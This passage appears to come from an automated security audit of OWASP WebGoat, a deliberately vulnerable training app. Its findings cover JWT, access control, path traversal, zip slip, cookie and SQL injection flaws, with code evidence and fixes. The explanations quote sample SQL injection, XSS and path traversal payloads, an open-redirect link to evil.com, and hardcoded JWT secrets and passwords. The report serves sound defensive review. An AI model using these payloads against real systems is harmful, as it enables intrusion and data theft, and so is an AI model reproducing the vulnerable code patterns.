- **Explanation**: The endpoint `/IDOR/profile/{userId}` accepts a user-supplied `userId` path variable and directly uses it to look up and return another user's profile data. The only check performed is that the requested `userId` differs from the authenticated user's own ID (line 49), which is the *opposite* of a proper authorization check. There is no verification that the authenticated user is permitted to access the requested user's profile. An attacker can enumerate arbitrary `userId` values (e.g., by iterating over numeric IDs) and retrieve other users' profile information without any access control enforcement. The code comment on line 52–53 explicitly acknowledges this: *"secure code would ensure there was a horizontal access control check prior to dishing up the requested profile."*

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [CRITICAL] Hardcoded Cryptographic Signing Key

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:46`
- **CWE**: CWE-798
- **Evidence**:
```java
private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The HMAC-SHA512 signing key for JWTs is hardcoded directly in the source code. An attacker with access to the source (or who extracts it from the compiled artifact) can use this key to forge arbitrary JWTs with any claims (e.g., `"user": "Tom"`), completely bypassing authentication and authorization controls.

---

### [CRITICAL] Hardcoded Credentials

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45`
- **CWE**: CWE-798
- **Evidence**:
```java
public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
```
- **Explanation**: The user password is hardcoded in the source. Anyone with access to the source code or compiled bytecode can extract this credential and authenticate as the "Jerry" user, gaining valid JWT tokens.

---

### [HIGH] Expired JWT Tokens Accepted for Token Refresh

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:124`
- **CWE**: CWE-613
- **Evidence**:
```java
} catch (ExpiredJwtException e) {
    user = (String) e.getClaims().get("user");
    refreshToken = (String) json.get("refresh_token");
}
```
- **Explanation**: The `newToken` endpoint catches `ExpiredJwtException` and still extracts the user identity from the expired token's claims. This allows an attacker who possesses an expired (but validly signed) JWT to obtain a fresh access token and refresh token, effectively extending their session indefinitely without re-authentication.

---

### [MEDIUM] Insecure Refresh Token Storage and Lack of Rotation Binding

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:47`
- **CWE**: CWE-613
- **Evidence**:
```java
private static final List<String> validRefreshTokens = new ArrayList<>();
```
- **Explanation**: Refresh tokens are stored in a static, unbounded `ArrayList` with no expiration, no user-to-token binding, and no size limit. This design has multiple security implications: (1) refresh tokens never expire, (2) any valid refresh token can be used to mint tokens for any user (the user is derived from the access token, not bound to the refresh token), and (3) the list grows indefinitely, enabling a memory-exhaustion denial-of-service by repeatedly calling the login endpoint.

---

### [MEDIUM] Potential Reflected Cross-Site Scripting (XSS) via JWT Claim

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:100`
- **CWE**: CWE-79
- **Evidence**:
```java
return ok(failed(this).feedback("jwt-refresh-not-tom").feedbackArgs(user).build());
```
- **Explanation**: The `user` claim extracted from the JWT is passed directly into the response feedback without sanitization. If the frontend renders this feedback value without proper output encoding, an attacker can craft a JWT with a malicious `user` claim (e.g., `<script>alert(1)</script>`) to achieve reflected XSS. Since the attacker can forge tokens using the known signing key, they have full control over this value.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [MEDIUM] Hardcoded JWT Signing Secrets

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34-36`
- **CWE**: CWE-798
- **Evidence**:
```java
  public static final String[] SECRETS = {
    "victory", "business", "available", "shipping", "washington"
  };
```
- **Explanation**: The JWT signing secrets are hardcoded as a small, publicly visible array of common English words. An attacker who has access to the source code (or who guesses common words) can trivially brute-force the secret used to sign JWTs. With the secret, an attacker can forge arbitrary JWT tokens with any claims (e.g., setting `username` to `"WebGoat"` to bypass authentication), completely undermining the integrity of the JWT-based authentication mechanism.

---

### [MEDIUM] Verbose Exception Information Disclosure

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:77`
- **CWE**: CWE-209
- **Evidence**:
```java
    return failed(this).feedback("jwt-invalid-token").output(e.getMessage()).build();
```
- **Explanation**: The raw exception message from JWT parsing/validation failures is returned directly to the user. This can leak internal implementation details such as the JWT library version, the specific validation failure reason (e.g., signature mismatch vs. expired token vs. malformed structure), or even partial key information. An attacker can use these detailed error messages to iteratively probe and refine forged tokens, understanding exactly which validation step fails and adjusting their approach accordingly.

---

### [MEDIUM] Insecure Random Number Generator for Secret Selection

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:38`
- **CWE**: CWE-330
- **Evidence**:
```java
  public static final String JWT_SECRET =
      TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: `java.util.Random` is a linear congruential generator that is not cryptographically secure. Its internal state can be reconstructed from a small number of outputs. An attacker who observes multiple JWT tokens (and knows the candidate secrets) can potentially predict which secret is selected in future sessions. Combined with the small keyspace (only 5 values), this makes the secret selection process entirely predictable, facilitating token forgery.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [CRITICAL] Hardcoded JWT Signing Secret

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-798
- **Evidence**:
```java
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
- **Explanation**: The HMAC signing key for all JWT tokens is hardcoded as the Base64 encoding of the trivially guessable string `"victory"`. An attacker who discovers or guesses this key can forge arbitrary JWT tokens — including setting the `"admin"` claim to `"true"` — to bypass all authorization checks (e.g., the admin-only vote reset at line 202).

---

### [HIGH] JWT Signature Not Verified (Algorithm "none" Bypass)

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:141`
- **CWE**: CWE-347
- **Evidence**:
```java
Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(accessToken);
```
- **Explanation**: The JWT parser is used without calling `.requireSignature()` or equivalent verification enforcement. An attacker can craft a token with the `"alg":"none"` header and no signature. Depending on the jjwt library version, the token may be accepted without cryptographic verification, allowing complete authentication/authorization bypass. This pattern repeats at lines 177 and 200.

---

### [HIGH] Authorization Bypass via Substring Matching on User Claim

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:111`
- **CWE**: CWE-863
- **Evidence**:
```java
private static String validUsers = "TomJerrySylvester";
// ...
if (validUsers.contains(user)) {
```
- **Explanation**: The `validUsers` string is used with `String.contains()`, which checks for substring presence rather than exact membership. A user value of `"Tom"`, `"Jerry"`, `"Sylvester"`, or even `"oJ"` (a substring spanning two names) will pass validation. An attacker can register or forge a token with any substring of the concatenated names to gain authenticated access, bypassing the intended user whitelist.

---

### [MEDIUM] JWT Token Cookie Missing Security Flags

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120`
- **CWE**: CWE-614
- **Evidence**:
```java
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The `access_token` cookie is set without `HttpOnly`, `Secure`, or `SameSite` attributes. Without `HttpOnly`, the token is accessible via JavaScript (exacerbating XSS impact). Without `Secure`, the token can be transmitted over unencrypted HTTP. Without `SameSite`, the token is sent on cross-site requests, enabling CSRF attacks.

---

### [LOW] Exception Details Leaked in Error Response

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:210`
- **CWE**: CWE-209
- **Evidence**:
```java
return failed(this).feedback("jwt-invalid-token").output(e.toString()).build();
```
- **Explanation**: When JWT parsing fails, the full exception string (which may include internal class names, library versions, or parsing details) is returned to the client. This information disclosure aids an attacker in fingerprinting the JWT library and version, facilitating targeted attacks such as algorithm confusion or known CVE exploitation.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [CRITICAL] SQL Injection via JWT `kid` Header

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```java
final String kid = (String) header.get("kid");
try (var connection = dataSource.getConnection()) {
    ResultSet rs =
        connection
            .createStatement()
            .executeQuery(
                "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` (Key ID) value is extracted directly from the attacker-controlled JWT header and concatenated into a SQL query without any sanitization or parameterization. An attacker can craft a JWT with a malicious `kid` header value (e.g., `' OR '1'='1` or a UNION-based injection payload) to manipulate the query. This allows the attacker to:

1. **Bypass JWT signature verification** by injecting a query that returns a known signing key (e.g., `' UNION SELECT 'aGVsbG8=' --`), enabling them to forge valid tokens for any user.
2. **Extract arbitrary data** from the database via blind or UNION-based SQL injection.
3. **Cause denial of service** by injecting destructive SQL commands.

The fix is to use a `PreparedStatement` with a parameterized query instead of string concatenation.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [MEDIUM] Sensitive Information Logged in Weakly Encoded Format

- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31`
- **CWE**: CWE-532 (Insertion of Sensitive Information into Log File)
- **Evidence**:
```java
    log.info(
        "Password for Admin: {}",
        Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
```
- **Explanation**: The application logs a password (stored in `this.password`) at INFO level during object construction. While the password is Base64-encoded, Base64 is **not encryption** — it is a trivially reversible encoding that provides zero confidentiality. Any actor or process with access to the application logs (log files, log aggregation systems, SIEM dashboards, stdout captures) can trivially decode the value and recover the plaintext password. An attacker who can read logs (e.g., via a log disclosure vulnerability, shared log infrastructure, or insider access) can extract the admin password and authenticate successfully at line 43.

> **Note:** This file is part of the OWASP WebGoat intentionally-vulnerable training application, so this vulnerability is by design for educational purposes.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [MEDIUM] Reflected Cross-Site Scripting (XSS) via Insufficient Input Sanitization

- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java`:27
- **CWE**: CWE-79
- **Evidence**:
```java
   27      username = username.replace("\n", "<br/>");
   28      if (username.contains("<p>") || username.contains("<div>")) {
   29        return failed(this).output("Try to think of something simple ").build();
   30      }
   31      if (username.indexOf("<br/>") < username.indexOf("admin")) {
   32        return success(this).output(username).build();
   33      }
   34      return failed(this).output(username).build();
```
- **Explanation**: The application takes the user-supplied `username` parameter and only replaces newline characters with `<br/>` tags. It then attempts to block specific HTML tags (`<p>` and `<div>`) via a blacklist check. However, this blacklist is trivially bypassable using other HTML tags or event handlers (e.g., `<img src=x onerror=alert(1)>`, `<svg onload=alert(1)>`, or `<script>alert(1)</script>`). The unsanitized input is subsequently passed to the `output()` method, which typically renders the content in the HTTP response. An attacker can exploit this to execute arbitrary JavaScript in the context of the victim's browser, leading to session hijacking, credential theft, or unauthorized actions.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [MEDIUM] Weak Password Hashing Using Single-Round SHA-256 with Predictable Salt

- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:33`
- **CWE**: CWE-327
- **Evidence**:
```java
MessageDigest md = MessageDigest.getInstance("SHA-256");
// salting is good, but static & too predictable ... short too for a salt
String salted = password + passwordSalt + username;
byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
return Base64.getEncoder().encodeToString(hash);
```
- **Explanation**: Passwords are hashed using a single round of SHA-256, a fast general-purpose hash function not designed for password storage. An attacker who obtains the hash can perform high-speed brute-force or dictionary attacks using GPUs (billions of attempts per second). The salt is described as static and predictable, further weakening the protection. A proper password hashing function such as bcrypt, scrypt, or Argon2id should be used instead, as they are intentionally slow and memory-hard, making brute-force attacks computationally infeasible.

### [LOW] Sensitive Credential Material Concatenated Without Delimiters

- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:35`
- **CWE**: CWE-323
- **Evidence**:
```java
String salted = password + passwordSalt + username;
```
- **Explanation**: The password, salt, and username are concatenated without any delimiter, which can create hash boundary ambiguity. For example, `password="abc", salt="de", username="f"` produces the same input string as `password="ab", salt="cde", username="f"`. This ambiguity could allow an attacker to generate valid hashes for one set of credentials that match another, potentially enabling credential substitution or confusion attacks depending on how the hash is later verified.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Missing Function Level Access Control on User Listing Endpoints

- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:34`
- **CWE**: CWE-862
- **Evidence**:
```java
  @GetMapping(path = {"access-control/users"})
  public ModelAndView listUsers() {

    ModelAndView model = new ModelAndView();
    model.setViewName("list_users");
    List<User> allUsers = userRepository.findAllUsers();
    model.addObject("numUsers", allUsers.size());
    // add display user objects in place of direct users
    List<DisplayUser> displayUsers = new ArrayList<>();
    for (User user : allUsers) {
      displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
    }
    model.addObject("allUsers", displayUsers);

    return model;
  }

  @GetMapping(
      path = {"access-control/users"},
      consumes = "application/json")
  @ResponseBody
  public ResponseEntity<List<DisplayUser>> usersService() {
    return ResponseEntity.ok(
        userRepository.findAllUsers().stream()
            .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
            .collect(Collectors.toList()));
  }
```
- **Explanation**: Both `listUsers()` and `usersService()` return the full list of all users—including their usernames and password hashes—without performing any authorization check. Any unauthenticated or low-privileged user can access these endpoints and enumerate all accounts. An attacker can harvest password hashes (protected only by a simple salt) and attempt offline brute-force or rainbow-table attacks to recover plaintext passwords, leading to full account compromise.

---

### [HIGH] Missing Function Level Access Control on User Creation Endpoint

- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:81`
- **CWE**: CWE-862
- **Evidence**:
```java
  @PostMapping(
      path = {"access-control/users", "access-control/users-admin-fix"},
      consumes = "application/json",
      produces = "application/json")
  @ResponseBody
  public User addUser(@RequestBody User newUser) {
    try {
      userRepository.save(newUser);
      return newUser;
    } catch (Exception ex) {
      log.error("Error creating new User", ex);
      return null;
    }
  }
```
- **Explanation**: The `addUser` endpoint is mapped to both `access-control/users` and `access-control/users-admin-fix` but performs no authorization check whatsoever. Any user—including unauthenticated users—can create new accounts. An attacker can exploit this to create privileged/admin accounts (by crafting a `User` JSON body with `admin: true`), achieving full privilege escalation and complete application takeover.

---

### [MEDIUM] Password Hash Exposure via API Response

- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:57`
- **CWE**: CWE-200
- **Evidence**:
```java
  public ResponseEntity<List<DisplayUser>> usersService() {
    return ResponseEntity.ok(
        userRepository.findAllUsers().stream()
            .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
            .collect(Collectors.toList()));
  }
```
- **Explanation**: The `usersService()` endpoint returns `DisplayUser` objects that include password hashes (salted with `PASSWORD_SALT_SIMPLE`) in the JSON response body. Even if the endpoint were access-controlled, exposing password hashes to the client is unnecessary and dangerous. An attacker who obtains these hashes can perform offline cracking attacks. Password hashes should never be included in API responses.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [HIGH] Open Redirect

- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:21`
- **CWE**: CWE-601
- **Evidence**:
```java
  @GetMapping("/OpenRedirect/realRedirect")
  public ModelAndView real(@RequestParam("url") String url) {
    // Intentionally vulnerable: no validation
    return new ModelAndView("redirect:" + url);
  }
```
- **Explanation**: The `url` request parameter is taken directly from user input and concatenated into the redirect target without any validation or allowlist check. An attacker can craft a link such as `/OpenRedirect/realRedirect?url=https://evil.com` that issues an HTTP 302 redirect to an arbitrary external site. Because the redirect originates from a trusted domain, the attacker can use this to phish users (the URL bar briefly shows the legitimate domain), bypass naive URL-based security controls, or chain with other attacks (e.g., OAuth token theft via open redirect). The fix is to validate the parameter against a whitelist of allowed destinations or restrict it to relative paths only.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Path Traversal via Unsanitized `fullName` in File Creation

- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: The `fullName` parameter is used directly to construct a `File` object without any sanitization. An attacker can supply a value containing directory traversal sequences (e.g., `../../../../etc/malicious`) to write files outside the intended upload directory. While `attemptWasMade` detects the traversal *after* the file has already been created and written to, the destructive write operation has already occurred. This allows an attacker to overwrite arbitrary files on the server's filesystem with attacker-controlled content.

---

### [HIGH] Path Traversal via Unsanitized `username` in Directory Creation and Deletion

- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:70`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
if (uploadDirectory.exists()) {
    FileSystemUtils.deleteRecursively(uploadDirectory);
}
Files.createDirectories(uploadDirectory.toPath());
```
- **Explanation**: The `username` parameter is concatenated directly into a file path without sanitization. If an attacker can control the `username` value (e.g., via a manipulated request parameter), they can inject traversal sequences (e.g., `../../important_dir`) to cause `FileSystemUtils.deleteRecursively` to delete arbitrary directories on the server, or to create directories in unintended locations. This is a destructive path traversal that can lead to data loss or denial of service.

---

### [MEDIUM] Arbitrary File Read via Path Traversal in `getProfilePictureAsBase64`

- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:103`
- **CWE**: CWE-22
- **Evidence**:
```java
var profilePictureDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
var profileDirectoryFiles = profilePictureDirectory.listFiles();
```
- **Explanation**: The `username` parameter is used unsanitized to construct a directory path. An attacker who can influence `username` (e.g., `../../..`) can cause the application to list files in arbitrary directories on the server. If a file with a `.jpg` or `.png` extension exists in the targeted directory, its contents will be read and returned to the attacker as a base64-encoded response, resulting in information disclosure.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [MEDIUM] Incomplete Path Traversal Sanitization in `fullNameFix` Parameter

- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```java
return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The sanitization of the `fullNameFix` parameter uses a naive single-pass `String.replace("../", "")` to strip directory traversal sequences. This is vulnerable to bypass using nested payloads such as `....//` — after removing the inner `../`, the remaining characters `..` + `/` reconstitute `../`. An attacker can exploit this to perform path traversal via the `fullName` parameter, potentially writing files to arbitrary locations on the server's filesystem (depending on how `super.execute()` uses the value). The correct fix would be to use a recursive/looping replacement, canonicalize the resulting path, or validate that the final path remains within the expected directory.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [MEDIUM] Path Traversal via Insufficient Input Validation

- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:93-101`
- **CWE**: CWE-22
- **Evidence**:
```java
var queryParams = request.getQueryString();
if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
  return ResponseEntity.badRequest()
      .body("Illegal characters are not allowed in the query params");
}
try {
  var id = request.getParameter("id");
  var catPicture =
      new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The blacklist-based filter on `getQueryString()` only blocks `..` and `/`. An attacker can bypass this on non-Windows systems by using backslashes (`\`) as path separators (e.g., `id=..\..\secret`) or by using URL-encoded variants that may be decoded differently between `getQueryString()` and `getParameter()`. The `id` parameter is then used unsanitized in a `File` constructor, enabling directory traversal to read arbitrary files outside the intended `cats` directory. The impact includes unauthorized disclosure of sensitive files on the server's filesystem.

---

### [LOW] Information Disclosure via Directory Listing in Error Response

- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:114-118`
- **CWE**: CWE-200
- **Evidence**:
```java
return ResponseEntity.status(HttpStatus.NOT_FOUND)
    .location(new URI("/PathTraversal/random-picture?id=" + catPicture.getName()))
    .body(
        StringUtils.arrayToCommaDelimitedString(catPicture.getParentFile().listFiles())
            .getBytes());
```
- **Explanation**: When the requested file does not exist, the server returns a 404 response whose body contains a comma-delimited listing of all files in the parent directory (`catPicture.getParentFile().listFiles()`). This leaks the names of files in the directory structure, revealing the existence of sensitive files (such as `path-traversal-secret.jpg`) and aiding an attacker in crafting targeted path-traversal payloads.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip – Arbitrary File Write via Path Traversal in Zip Entry Names

- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79`
- **CWE**: CWE-22
- **Evidence**:
```java
File f = new File(tmpZipDirectory.toFile(), e.getName());
InputStream is = zip.getInputStream(e);
Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
```
- **Explanation**: The entry name from the uploaded ZIP file (`e.getName()`) is used directly to construct the output file path without any validation or canonicalization. An attacker can craft a ZIP archive containing entries with names like `../../etc/cron.d/malicious` or `../../../path/to/webapp/file.jsp`. When `new File(tmpZipDirectory.toFile(), e.getName())` resolves the path, the `../` sequences cause the file to be written **outside** the intended temporary directory, enabling arbitrary file creation or overwrite on the server's filesystem. This can lead to remote code execution (e.g., by overwriting application JARs, writing a web shell, or modifying configuration files).

---

### [MEDIUM] Path Traversal via Unsanitized Original Filename

- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:72`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedZipFile = tmpZipDirectory.resolve(file.getOriginalFilename());
FileCopyUtils.copy(file.getBytes(), uploadedZipFile.toFile());
```
- **Explanation**: The original filename supplied by the client (`file.getOriginalFilename()`) is used directly in a path resolution without sanitization. While the code checks for a `.zip` extension, an attacker can supply a filename containing directory traversal sequences (e.g., `../../malicious.zip`). The `Path.resolve()` method will resolve such a path relative to `tmpZipDirectory`, potentially writing the uploaded file outside the temporary directory to an arbitrary location on the filesystem.

---

### [MEDIUM] Information Disclosure via Exception Message Leakage

- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:86`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (IOException e) {
    return failed(this).output(e.getMessage()).build();
}
```
- **Explanation**: The raw `IOException` message is returned directly to the client in the response. Exception messages can reveal internal server filesystem paths, directory structures, or other implementation details that aid an attacker in crafting more targeted exploits (e.g., understanding the server's directory layout for path traversal attacks).

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [MEDIUM] Reflected Cross-Site Scripting (XSS) via Exception Message

- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:93`
- **CWE**: CWE-79
- **Evidence**:
```java
  private AttackResult cookieLoginFlow(String cookieValue) {
    String cookieUsername;
    try {
      cookieUsername = EncDec.decode(cookieValue).toLowerCase();
    } catch (Exception e) {
      // for providing some instructive guidance, we won't return 4xx error here
      return failed(this).output(e.getMessage()).build();
    }
```
- **Explanation**: The `cookieValue` is taken directly from the user-supplied cookie and passed to `EncDec.decode()`. If decoding fails, the resulting exception message (`e.getMessage()`) is included in the response output without sanitization. An attacker can craft a malicious cookie value that causes the decoder to throw an exception containing attacker-controlled data (e.g., the raw input or a crafted error string). Since the output is rendered in the browser (via `@ResponseBody`), this allows reflected XSS. An attacker could trick a victim into sending a crafted cookie (e.g., via a link or subdomain cookie injection), and the payload would execute in the victim's browser context.

### [MEDIUM] Reflected Cross-Site Scripting (XSS) via Cookie Value in Response Output

- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:101`
- **CWE**: CWE-79
- **Evidence**:
```java
    return failed(this)
        .feedback("spoofcookie.cookie-login")
        .output(String.format(COOKIE_INFO, cookieUsername, cookieValue))
        .build();
```
- **Explanation**: The raw `cookieValue` (user-supplied cookie) is interpolated directly into the response output via `String.format(COOKIE_INFO, cookieUsername, cookieValue)`. The `COOKIE_INFO` format string contains HTML (`<br />`). If the `output()` method renders this as HTML in the response (which is typical for WebGoat's `AttackResult`), an attacker can inject HTML/JavaScript through the cookie value. For example, a cookie value that decodes to a valid username but also contains HTML-breaking characters in the raw value could lead to XSS. The `cookieValue` is not HTML-encoded before being placed into the response.

### [LOW] Hardcoded Credentials in Source Code

- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:38`
- **CWE**: CWE-798
- **Evidence**:
```java
  private static final Map<String, String> users =
      Map.of("webgoat", "webgoat", "admin", "admin", ATTACK_USERNAME, "apasswordfortom");
```
- **Explanation**: Usernames and passwords are hardcoded directly in the source code. While this is a training application (WebGoat), if this code pattern were replicated in production or if the application were deployed in a real environment, anyone with access to the source code or decompiled bytecode would have full knowledge of valid credentials. The password `"apasswordfortom"` is particularly sensitive as it reveals the target credential needed to complete the assignment.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [MEDIUM] Weak Encoding Used as Security Control (Spoofcookie Lesson)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20-28`
- **CWE**: CWE-327
- **Evidence**:
```java
  public static String encode(final String value) {
    if (value == null) {
      return null;
    }

    String encoded = value.toLowerCase() + SALT;
    encoded = revert(encoded);
    encoded = hexEncode(encoded);
    return base64Encode(encoded);
  }
```
- **Explanation**: The `encode` method uses only reversible, non-cryptographic transformations (string reversal, hex encoding, Base64 encoding) to "protect" cookie values. These are encoding schemes, not encryption — they provide zero confidentiality or integrity. An attacker who intercepts or observes an encoded cookie can trivially decode it by applying the inverse operations (Base64 decode → hex decode → reverse string → strip salt suffix). Furthermore, the `SALT` is a static, application-level constant (not per-user or per-session), so it can be extracted once from source code or by analyzing multiple encoded values, after which all cookie values can be forged or read. If this encoding is used to protect session or authorization cookies, an attacker can decode existing cookies to learn their contents and encode arbitrary forged cookies to impersonate other users.

### [LOW] Hardcoded Static Salt
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:16`
- **CWE**: CWE-798
- **Evidence**:
```java
  private static final String SALT = RandomStringUtils.randomAlphabetic(10);
```
- **Explanation**: The salt is generated once at class-loading time and remains constant for the entire application lifetime. It is not rotated, not per-user, and not per-session. An attacker who determines the salt value (e.g., by reading source code in this open-source project, or by analyzing enough encoded/decoded pairs) can trivially strip or append the salt to forge valid cookie values. A proper security control would use a unique, unpredictable, and ideally per-session secret.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [CRITICAL] SQL Injection via String Concatenation

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```java
query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";
```
- **Explanation**: The `accountName` parameter originates from the user-supplied `userid_6a` request parameter (line 44) and is directly concatenated into the SQL query string without any sanitization or parameterization. An attacker can inject arbitrary SQL by providing input such as `' UNION SELECT userid, user_name, password, cookie FROM user_system_data --`, enabling them to read, modify, or delete any data in the database, or potentially execute administrative operations on the database server.

---

### [MEDIUM] Verbose Error Information Disclosure

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:59`
- **CWE**: CWE-209
- **Evidence**:
```java
return failed(this)
    .output(this.getClass().getName() + " : " + e.getMessage() + YOUR_QUERY_WAS + query)
    .build();
```
- **Explanation**: When an exception occurs, the application returns the full Java class name, the raw exception message, and the complete SQL query string to the user. An attacker can leverage this to learn internal application structure, database schema details (table/column names), and database engine specifics, which significantly aids in crafting more effective SQL injection or other attacks. The same pattern is repeated at lines 77 and 90.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [CRITICAL] SQL Injection via String Concatenation

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
```
- **Explanation**: The `action` parameter, sourced directly from the user-supplied `action_string` request parameter (line 43), is concatenated into the SQL query without any sanitization or use of parameterized queries. An attacker can inject arbitrary SQL through the `action_string` parameter (e.g., `' OR 1=1 --`) to read, modify, or delete database contents, or potentially execute administrative operations on the database.

---

### [MEDIUM] Reflected Cross-Site Scripting (XSS) via Exception Message

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:79`
- **CWE**: CWE-79
- **Evidence**:
```java
return failed(this)
    .output(
        "<span class='feedback-negative'>"
            + e.getMessage()
            + "</span><br>"
            + output.toString())
    .build();
```
